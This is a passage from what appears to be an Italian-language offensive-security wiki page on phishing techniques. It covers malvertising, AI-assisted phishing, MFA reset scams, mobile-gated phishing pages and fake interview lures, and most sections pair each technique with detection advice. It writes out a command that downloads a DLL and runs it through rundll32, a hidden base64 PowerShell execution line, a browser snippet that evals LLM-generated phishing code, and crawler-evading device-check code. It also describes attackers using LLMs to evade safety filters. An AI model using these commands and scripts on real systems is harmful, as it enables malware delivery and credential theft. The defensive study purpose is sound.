  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * `Invoke-WebRequest` salva il payload in `%TEMP%`, una breve pausa nasconde le variazioni temporali della rete, poi `rundll32` chiama l’entry point esportato (`notepad`).
* La DLL invia segnali identificativi dell’host e interroga il C2 ogni pochi minuti. Le istruzioni remote arrivano come **PowerShell codificato in base64** , eseguito in modalità nascosta e con l’elusione dei criteri:
  ```powershell
  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * In questo modo si mantiene la flessibilità del C2 (il server può sostituire le istruzioni senza aggiornare la DLL) e si nascondono le finestre della console. Cercare processi PowerShell figli di `rundll32.exe` che usano insieme `-WindowStyle Hidden`, `FromBase64String` e `Invoke-Expression`.
* I difensori possono cercare callback HTTP(S) del formato `...page.php?tynor=<COMPUTER>sss<USER>` e intervalli di polling di 5 minuti dopo il caricamento della DLL.

---

## <span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>Malvertising attivato dalla visualizzazione tramite RTB

A differenza di un risultato di ricerca sponsorizzato, che richiede un clic, un annuncio RTB può caricare JavaScript di terze parti quando la sua creatività viene visualizzata su un sito web o in un’app. Citizen Lab ha osservato tag pubblicitari che contattano un server decisionale separato con identificativi pubblicitari. La maggior parte delle impression ha ricevuto una risposta vuota; alcune impression selezionate potevano ricevere JavaScript. Una risposta innocua durante la riproduzione non dimostra quindi che tutti i visitatori abbiano ricevuto gli stessi contenuti.<sup>[[14]](#references)</sup>

Questo è un **meccanismo di distribuzione**, non un exploit di per sé: l’esecuzione di JavaScript in un contesto di rendering degli annunci non installa automaticamente spyware. L’exploit sottostante del browser o del sistema operativo non è stato divulgato, quindi una singola impression pubblicitaria o una richiesta al server decisionale non costituiscono da sole una prova di infezione. Per il collegamento degli identificativi nel targeting RTB, consulta [Modellazione delle minacce e separazione delle identità](../../privacy/threat-modeling-and-identity-separation.md).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>Operazioni di phishing potenziate dall’IA
Gli aggressori ora concatenano **API di LLM e clonazione vocale** per creare esche completamente personalizzate e interagire in tempo reale.

| Livello | Esempi di utilizzo da parte di un attore di minacce |
|-------|-----------------------------|
|Automazione|Generare e inviare oltre 100.000 email/SMS con formulazioni variabili e link di tracciamento.|
|IA generativa|Creare email *uniche* che facciano riferimento a operazioni pubbliche di M&A e a battute interne tratte dai social media; usare la voce deepfake dell’amministratore delegato in una truffa con richiamata.|
|IA agentica|Registrare autonomamente domini, raccogliere informazioni di intelligence da fonti aperte e comporre email successive quando una vittima fa clic ma non invia le credenziali.|

**Difesa:**  
• Aggiungere **banner dinamici** che evidenzino i messaggi inviati tramite automazioni non attendibili (in presenza di anomalie ARC/DKIM).  
• Implementare **frasi di verifica biometriche vocali** per le richieste telefoniche ad alto rischio.  
• Simulare continuamente esche generate dall’IA nei programmi di sensibilizzazione: i modelli statici sono ormai obsoleti.

Vedi anche: abuso della navigazione agentica per il phishing delle credenziali:

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

Vedi anche: abuso degli strumenti CLI locali e di MCP da parte di agenti IA (per l’inventario e il rilevamento dei segreti):

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

## <span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>Assemblaggio a runtime di JavaScript di phishing assistito da LLM (generazione di codice nel browser)

Gli aggressori possono distribuire HTML dall’aspetto innocuo e **generare il programma di furto a runtime** chiedendo JavaScript a un’**API LLM attendibile** , quindi eseguendolo nel browser (ad es. `eval` o `<script>` dinamico).<sup>[[8]](#references)</sup>

1. **Prompt come offuscamento:** codificare gli URL di esfiltrazione e le stringhe Base64 nel prompt; modificare iterativamente la formulazione per aggirare i filtri di sicurezza e ridurre le allucinazioni.
2. **Chiamata API lato client:** al caricamento, JavaScript chiama un LLM pubblico (Gemini/DeepSeek/ecc.) o un proxy CDN; nell’HTML statico sono presenti soltanto il prompt e la chiamata API.
3. **Assemblare ed eseguire:** concatenare la risposta ed eseguirla (polimorfa a ogni visita):

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **Phishing/esfiltrazione:** il codice generato personalizza l’esca (ad es., analisi dei token di LogoKit) e invia le credenziali all’endpoint nascosto nel prompt.

**Caratteristiche di evasione**
- Il traffico raggiunge domini LLM noti o proxy CDN affidabili; a volte usa WebSocket verso un backend.
- Nessun payload statico; il JavaScript dannoso esiste solo dopo il rendering.
- Le generazioni non deterministiche producono stealer **unici** per ogni sessione.

**Idee per il rilevamento**
- Eseguire sandbox con JavaScript abilitato; segnalare **`eval` a runtime/creazione dinamica di script provenienti da risposte LLM**.
- Cercare POST dal front-end alle API LLM seguiti immediatamente da `eval`/`Function` sul testo restituito.
- Generare un avviso per i domini LLM non autorizzati nel traffico client, seguiti da invii POST di credenziali.

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>Affaticamento da MFA / variante di push bombing – ripristino forzato
Oltre al classico push bombing, gli operatori si limitano a **forzare una nuova registrazione MFA** durante la chiamata all’help desk, invalidando il token esistente dell’utente. Qualsiasi successiva richiesta di accesso apparirà legittima alla vittima.

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

Monitorare gli eventi AzureAD/AWS/Okta in cui **`deleteMFA` + `addMFA`** si verificano **entro pochi minuti dallo stesso IP**.



## <span class="translation-source-anchor" id="clipboard-hijacking--pastejacking"></span>Dirottamento degli appunti / Pastejacking

Gli aggressori possono copiare silenziosamente comandi dannosi negli appunti della vittima da una pagina web compromessa o con typosquatting, quindi indurre l’utente a incollarli in **Win + R**, **Win + X** o in una finestra del terminale, eseguendo codice arbitrario senza alcun download o allegato.


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Phishing mobile e distribuzione di app dannose (Android e iOS)


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>Dirottamento del collegamento di dispositivi WhatsApp tramite ingegneria sociale con QR code
* Una pagina esca (ad es., un falso “canale” ministeriale/CERT) mostra un QR code di WhatsApp Web/Desktop e invita la vittima a scansionarlo, aggiungendo segretamente l’aggressore come **dispositivo collegato**.<sup>[[12]](#references)</sup>
* L’aggressore ottiene immediatamente visibilità su chat e contatti, finché la sessione non viene rimossa. In seguito, le vittime potrebbero visualizzare una notifica di “nuovo dispositivo collegato”; i difensori possono cercare eventi di collegamento di dispositivi insoliti poco dopo le visite a pagine QR non attendibili.

### <span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>Phishing vincolato ai dispositivi mobili per eludere crawler e sandbox
Gli operatori vincolano sempre più spesso i flussi di phishing a un semplice controllo del dispositivo, così che i crawler desktop non raggiungano mai le pagine finali. Uno schema comune consiste in un piccolo script che verifica la presenza di un DOM compatibile con il touch e invia il risultato a un endpoint server; i client non mobili ricevono HTTP 500 (o una pagina vuota), mentre agli utenti mobili viene mostrato il flusso completo.<sup>[[7]](#references)</sup>

Frammento client minimale (logica tipica):

```html
<script src="/static/detect_device.js"></script>
```

Logica di `detect_device.js` (semplificata):

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

Comportamento del server osservato spesso:
- Imposta un cookie di sessione durante il primo caricamento.
- Accetta `POST /detect {"is_mobile":true|false}`.
- Restituisce 500 (o un segnaposto) alle richieste GET successive quando `is_mobile=false`; mostra il phishing solo se `true`.

Euristiche di rilevamento e ricerca delle minacce:
- Query di urlscan: `filename:"detect_device.js" AND page.status:500`
- Telemetria web: sequenza di `GET /static/detect_device.js` → `POST /detect` → HTTP 500 per i dispositivi non mobili; i percorsi legittimi delle vittime da dispositivi mobili restituiscono 200, seguiti da HTML/JS.
- Bloccare o esaminare attentamente le pagine che basano i contenuti esclusivamente su `ontouchstart` o su controlli simili del dispositivo.

Suggerimenti per la difesa:
- Eseguire i crawler con impronte digitali simili a quelle dei dispositivi mobili e JavaScript abilitato per rivelare i contenuti nascosti.
- Generare un avviso in caso di risposte 500 sospette successive a `POST /detect` su domini registrati di recente.

## <span class="translation-source-anchor" id="server-gated-camera-checks-in-fake-interviews"></span>Controlli della fotocamera subordinati al server nei colloqui falsi

Un portale per colloqui falsi può presentare un malfunzionamento della fotocamera come motivo per installare un presunto driver. In un portale, il pulsante Avvia leggeva `driverStatus` fornito dal server per l'account **prima** di chiamare `navigator.mediaDevices.getUserMedia()`. Quando lo stato era zero, saltava la richiesta di accesso alla fotocamera, mostrava per sei secondi un messaggio di verifica in corso e poi visualizzava un errore di compatibilità. La richiesta di accesso effettiva alla fotocamera era riservata agli account contrassegnati come dotati del driver installato. Il video era facoltativo, quindi l'errore era un'esca, non un requisito tecnico.<sup>[[15]](#references)</sup>

L'errore indirizzava i candidati a una pagina con una «configurazione consigliata di VS Code». La pagina selezionava un download specifico per la piattaforma in base allo user agent del browser e chiedeva al candidato di eseguirlo localmente; il programma di installazione scaricato recuperava ed eseguiva un loader Node. Aprire la pagina della fotocamera da solo non lo eseguiva. Lo stesso processo di selezione offriva anche un progetto da svolgere a casa con un [trigger del plugin Tailwind in fase di build](../../pentesting-web/dependency-confusion.md#related-pattern-build-time-execution-through-a-project-plugin).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Generazione di varianti di dominio usate nel phishing (Zeltser)](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [Individuare il phishing: strumenti e tecniche (0xPatrik)](https://0xpatrik.com/phishing-domains/)
- [3] [Rubare credenziali e aggirare l'autenticazione a due fattori usando noVNC (mr.d0x)](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [Rubando sessioni e aggirando l'autenticazione a due fattori con EvilnoVNC (darkbyte.net)](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [Come installare e configurare DKIM con Postfix su Debian Wheezy (DigitalOcean)](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [Rapporto globale 2025 sugli interventi di risposta agli incidenti di Unit 42 – Edizione sul social engineering](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [Smishing silenzioso: infrastrutture di phishing con accesso limitato ai dispositivi mobili ed euristiche (Sekoia.io)](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [La nuova frontiera degli attacchi di assemblaggio in fase di esecuzione: uso degli LLM per generare JavaScript di phishing in tempo reale](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [Furto d'identità, dirottamento dei clic e TDS: dentro un ecosistema di distribuzione di malware](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [Bitsquatting di Windows.com (Remy Hax)](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [Dirottamento del traffico verso windows.com di Microsoft tramite modifica dei bit (BleepingComputer)](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
- [12] [Amore? In realtà: una falsa app di incontri usata come esca in una campagna mirata di spyware in Pakistan](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [Indicatori di compromissione e campioni di ESET GhostChat](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [Smascherare AdFection: come Discover-Tech ha trasformato la pubblicità mirata in un canale per spyware mercenario senza clic](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)
- [15] [Ricerca sulla sicurezza di JFrog - Contagious Interview - Un colloquio dall'infezione](https://research.jfrog.com/post/accurasofthire-fake-interview)
- [16] [Check Point Research: non è tutto oro quel che luccica](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
